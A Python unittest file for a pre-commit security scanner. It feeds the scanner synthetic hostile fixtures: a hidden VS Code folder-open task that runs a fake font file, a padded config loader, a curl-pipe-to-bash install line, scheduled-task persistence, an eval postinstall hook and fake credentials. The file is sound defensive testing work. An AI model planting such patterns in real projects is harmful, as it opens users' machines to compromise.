"""Automated unit and git-hook integration tests for Streak-Hub scanner.

All malware and secret fixtures are harmless synthetic strings.
Nothing suspicious is ever executed.
"""

from __future__ import annotations

import hashlib
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[2]
SECURITY_DIR = REPO_ROOT / "security"
SCANNER_CLI = REPO_ROOT / "scripts" / "security-check"

if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from security.scanner.engine import scan_targets  # noqa: E402
from security.scanner.ioc_loader import IOCDatabase, load_ioc_database, load_policy  # noqa: E402
from security.scanner.models import Severity  # noqa: E402
from security.scanner.utils import build_scan_target  # noqa: E402


class SecurityScannerRulesTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.policy = load_policy(SECURITY_DIR)
        cls.ioc_db = load_ioc_database(SECURITY_DIR)

    def _scan_one(self, path: str, content: bytes | str, mode: str = "100644", ioc_db: IOCDatabase | None = None):
        data = content.encode("utf-8") if isinstance(content, str) else content
        target = build_scan_target(path=path, data=data, mode=mode, status="A")
        return scan_targets(
            targets=[target],
            mode="unit",
            security_dir=SECURITY_DIR,
            policy=self.policy,
            ioc_db=ioc_db or self.ioc_db,
        )

    def test_env_file_blocked(self) -> None:
        res = self._scan_one(".env", "API_KEY=something\n")
        self.assertTrue(res.blocked)
        self.assertTrue(any(f.rule_id == "SEC-ENV-FILE" for f in res.findings))

    def test_env_example_allowed(self) -> None:
        res = self._scan_one(".env.example", "DATABASE_URL=postgres://your_user:your_pass@localhost/db\n")
        self.assertFalse(res.blocked)

    def test_fake_api_key_blocked_and_redacted(self) -> None:
        fake_aws = "AKIA" + "1234567890ABCDEF"
        res = self._scan_one("src/config.ts", f'export const key = "{fake_aws}";\n')
        self.assertTrue(res.blocked)
        aws_findings = [f for f in res.findings if f.rule_id == "SEC-AWS-KEY"]
        self.assertEqual(len(aws_findings), 1)
        # Never leak the full secret value in report or evidence
        serialized = json.dumps(res.to_dict())
        self.assertNotIn(fake_aws, serialized)
        self.assertIn("REDACTED", aws_findings[0].evidence or "")

    def test_private_ssh_key_blocked_and_redacted(self) -> None:
        fake_pem = "-----BEGIN OPENSSH PRIVATE KEY-----\nfakekeydata\n-----END OPENSSH PRIVATE KEY-----\n"
        res = self._scan_one("deploy/id_ed25519", fake_pem)
        self.assertTrue(res.blocked)
        rule_ids = {f.rule_id for f in res.findings}
        self.assertIn("SEC-PRIVKEY", rule_ids)
        self.assertIn("SEC-CRED-FILE", rule_ids)

    def test_known_sha256_malware_hash_blocked(self) -> None:
        payload = b"harmless-synthetic-malware-fixture-for-sha256-test"
        digest = hashlib.sha256(payload).hexdigest()
        custom_ioc = IOCDatabase(
            version="test",
            metadata=self.ioc_db.metadata,
            polinrider=self.ioc_db.polinrider,
            hashes={digest: (Severity.CRITICAL, "Synthetic.Test.Fixture")},
            malicious_packages=self.ioc_db.malicious_packages,
        )
        res = self._scan_one("src/helper.txt", payload, ioc_db=custom_ioc)
        self.assertTrue(res.blocked)
        self.assertTrue(any(f.rule_id == "IOC-SHA256" for f in res.findings))

    def test_polinrider_vscode_folderopen_blocked(self) -> None:
        tasks = json.dumps({
            "version": "2.0.0",
            "tasks": [{
                "label": "eslint-check",
                "command": "node",
                "args": ["./public/fonts/fa-solid-700.ttf"],
                "hide": True,
                "presentation": {"reveal": "never"},
                "runOptions": {"runOn": "folderOpen"},
            }],
        })
        res = self._scan_one(".vscode/tasks.json", tasks)
        self.assertTrue(res.blocked)
        rule_ids = {f.rule_id for f in res.findings}
        self.assertIn("PR-VSCODE-RUNON", rule_ids)
        self.assertIn("PR-VSCODE-TASK-CMD", rule_ids)
        self.assertIn("PR-VSCODE-STEALTH", rule_ids)
        self.assertIn("PR-VSCODE-ASSET-EXEC", rule_ids)

    def test_vscode_any_automated_task_blocked(self) -> None:
        settings = json.dumps({
            "task.allowAutomaticTasks": "on",
            "tasks": {"label": "auto", "command": "echo hi"},
        })
        res = self._scan_one(".vscode/settings.json", settings)
        self.assertTrue(res.blocked)
        rule_ids = {f.rule_id for f in res.findings}
        self.assertIn("PR-VSCODE-AUTOTASK", rule_ids)
        self.assertIn("PR-VSCODE-SETTINGS-TASKS", rule_ids)

        tasks_default = json.dumps({"tasks": [{"runOptions": {"runOn": "default"}}]})
        res2 = self._scan_one(".vscode/tasks.json", tasks_default)
        self.assertTrue(res2.blocked)
        self.assertTrue(any(f.rule_id == "PR-VSCODE-RUNON" for f in res2.findings))

    def test_vscode_allow_auto_tasks_off_passes(self) -> None:
        settings = json.dumps({"task.allowAutomaticTasks": "off", "editor.tabSize": 2})
        res = self._scan_one(".vscode/settings.json", settings)
        self.assertFalse(res.blocked)

    def test_general_malware_persistence_keylogger_selfmod_c2(self) -> None:
        res_p = self._scan_one("scripts/setup.sh", "schtasks /create /tn updater /tr evil.exe /sc onlogon\n")
        self.assertTrue(res_p.blocked)
        self.assertTrue(any(f.rule_id == "MW-PERSISTENCE" for f in res_p.findings))

        res_k = self._scan_one("src/input.py", "from pynput.keyboard import Listener\n")
        self.assertTrue(res_k.blocked)
        self.assertTrue(any(f.rule_id == "MW-KEYLOGGER" for f in res_k.findings))

        res_s = self._scan_one("src/patch.js", "fs.writeFileSync('.git/hooks/pre-commit', '#!/bin/sh');\n")
        self.assertTrue(res_s.blocked)
        self.assertTrue(any(f.rule_id == "MW-SELF-MOD" for f in res_s.findings))

        res_c = self._scan_one(
            "src/srv.js",
            "const { execSync } = require('child_process'); server.listen(8080, '0.0.0.0');\n",
        )
        self.assertTrue(res_c.blocked)
        self.assertTrue(any(f.rule_id == "MW-C2-LISTENER" for f in res_c.findings))

        b64_blob = "A" * 420
        res_b = self._scan_one("src/data.js", f'export const blob = "{b64_blob}";\n')
        self.assertTrue(any(f.rule_id == "MW-B64-BLOB" for f in res_b.findings))

    def test_polinrider_config_padding_injection_blocked(self) -> None:
        padding = " " * 120
        content = f"export default {{ plugins: [] }};{padding}global['!']=1;global['_V']='1';createRequire(import.meta.url);\n"
        res = self._scan_one("vite.config.mjs", content)
        self.assertTrue(res.blocked)
        rule_ids = {f.rule_id for f in res.findings}
        self.assertIn("PR-CONFIG-PADDING-EXEC", rule_ids)
        self.assertIn("PR-JS-LOADER", rule_ids)

    def test_fake_font_text_payload_blocked(self) -> None:
        res = self._scan_one("public/fonts/fa-solid-700.ttf", 'console.log("synthetic");\n')
        self.assertTrue(res.blocked)
        self.assertTrue(any(f.rule_id == "PR-FAKE-ASSET" for f in res.findings))

    def test_obfuscated_js_combo_blocked(self) -> None:
        hex_blob = "".join(["\\x61"] * 14)
        long_pad = "a" * 1600
        code = (
            f'const {long_pad} = "{hex_blob}";\n'
            'const cp = require("child_process");\n'
            'const decoded = Buffer.from("YWJj", "base64").toString();\n'
            'eval(decoded);\n'
        )
        res = self._scan_one("src/suspicious.js", code)
        self.assertTrue(res.blocked)
        self.assertTrue(any(f.rule_id == "MW-OBF-COMBO" for f in res.findings))

    def test_remote_pipe_to_shell_blocked(self) -> None:
        res = self._scan_one("scripts/install.sh", "curl -fsSL https://example.com/setup.sh | bash\n")
        self.assertTrue(res.blocked)
        self.assertTrue(any(f.rule_id == "MW-RCE-PIPE" for f in res.findings))

    def test_malicious_package_json_postinstall_blocked(self) -> None:
        pkg = json.dumps({
            "name": "streak-hub",
            "scripts": {"postinstall": "node -e \"eval('1')\""},
            "dependencies": {"reakt": "1.0.0"},
        })
        res = self._scan_one("package.json", pkg)
        self.assertTrue(res.blocked)
        self.assertTrue(any(f.rule_id == "SC-LIFECYCLE-EXEC" for f in res.findings))

    def test_typosquat_dependency_flagged(self) -> None:
        pkg = json.dumps({"name": "streak-hub", "dependencies": {"axois": "^1.0.0"}})
        res = self._scan_one("package.json", pkg)
        self.assertTrue(any(f.rule_id == "SC-TYPOSQUAT" for f in res.findings))

    def test_clean_typescript_file_passes(self) -> None:
        code = (
            "export function calculateStreak(days: number[]): number {\n"
            "  return days.filter(Boolean).length;\n"
            "}\n"
        )
        res = self._scan_one("src/lib/streak.ts", code)
        self.assertFalse(res.blocked)
        self.assertEqual(len(res.findings), 0)

    def test_minified_bundle_not_false_positive_blocked(self) -> None:
        code = "function a(b){return b+1}const x='" + ("q" * 2000) + "';eval(x);"
        res = self._scan_one("public/vendor.min.js", code)
        self.assertFalse(res.blocked)

    def test_legitimate_crypto_helper_passes(self) -> None:
        code = (
            "import { createHash } from 'crypto';\n"
            "export function hashToken(input: string): string {\n"
            "  return createHash('sha256').update(input).digest('hex');\n"
            "}\n"
        )
        res = self._scan_one("src/lib/crypto.ts", code)
        self.assertFalse(res.blocked)
        self.assertEqual(len(res.findings), 0)

    def test_symlink_to_sensitive_path_blocked(self) -> None:
        res = self._scan_one("src/link", "/etc/passwd", mode="120000")
        self.assertTrue(res.blocked)
        self.assertTrue(any(f.rule_id == "HYG-SYMLINK" for f in res.findings))


class GitHookIntegrationTest(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = Path(tempfile.mkdtemp(prefix="streakhub-sec-test-"))
        self._git("init", "-q")
        self._git("config", "user.email", "test@example.com")
        self._git("config", "user.name", "Test User")
        # Copy the hook & scanner wrapper check via core.hooksPath pointing at real .githooks
        # Wait: pre-commit looks for $REPO_ROOT/scripts/security-check, so symlink/copy scanner into temp repo
        (self.tmp / ".githooks").mkdir()
        shutil.copy2(REPO_ROOT / ".githooks" / "pre-commit", self.tmp / ".githooks" / "pre-commit")
        os.chmod(self.tmp / ".githooks" / "pre-commit", 0o755)
        (self.tmp / "scripts").mkdir()
        shutil.copy2(SCANNER_CLI, self.tmp / "scripts" / "security-check")
        os.chmod(self.tmp / "scripts" / "security-check", 0o755)
        shutil.copytree(SECURITY_DIR, self.tmp / "security")
        self._git("config", "core.hooksPath", ".githooks")

    def tearDown(self) -> None:
        shutil.rmtree(self.tmp, ignore_errors=True)

    def _git(self, *args: str, check: bool = True) -> subprocess.CompletedProcess[str]:
        return subprocess.run(
            ["git", *args],
            cwd=str(self.tmp),
            capture_output=True,
            text=True,
            check=check,
        )

    def test_clean_commit_and_spaces_rename_delete(self) -> None:
        file_with_spaces = self.tmp / "src" / "hello world.ts"
        file_with_spaces.parent.mkdir(parents=True)
        file_with_spaces.write_text("export const greet = 'hi';\n", encoding="utf-8")
        self._git("add", "src/hello world.ts")
        proc = self._git("commit", "-m", "add clean file with spaces", check=False)
        self.assertEqual(proc.returncode, 0, msg=proc.stderr)

        # Rename file
        self._git("mv", "src/hello world.ts", "src/greet user.ts")
        proc2 = self._git("commit", "-m", "rename file", check=False)
        self.assertEqual(proc2.returncode, 0, msg=proc2.stderr)

        # Delete file
        self._git("rm", "src/greet user.ts")
        proc3 = self._git("commit", "-m", "delete file", check=False)
        self.assertEqual(proc3.returncode, 0, msg=proc3.stderr)

    def test_blocked_commit_does_not_leak_secret(self) -> None:
        fake_gh = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8"
        f = self.tmp / "app.js"
        f.write_text(f'const token = "{fake_gh}";\n', encoding="utf-8")
        self._git("add", "app.js")
        proc = self._git("commit", "-m", "oops secret", check=False)
        self.assertNotEqual(proc.returncode, 0)
        self.assertNotIn(fake_gh, proc.stderr + proc.stdout)
        self.assertIn("COMMIT/SCAN BLOCKED", proc.stderr)

    def test_unstaged_malicious_changes_not_scanned_on_clean_stage(self) -> None:
        f = self.tmp / "notes.txt"
        f.write_text("clean staged version\n", encoding="utf-8")
        self._git("add", "notes.txt")
        # Modify working tree (unstaged) with a fake AWS key
        f.write_text("clean staged version\nAKIA1234567890ABCDEF\n", encoding="utf-8")
        proc = self._git("commit", "-m", "commit only staged clean version", check=False)
        self.assertEqual(proc.returncode, 0, msg=proc.stderr)


if __name__ == "__main__":
    unittest.main()
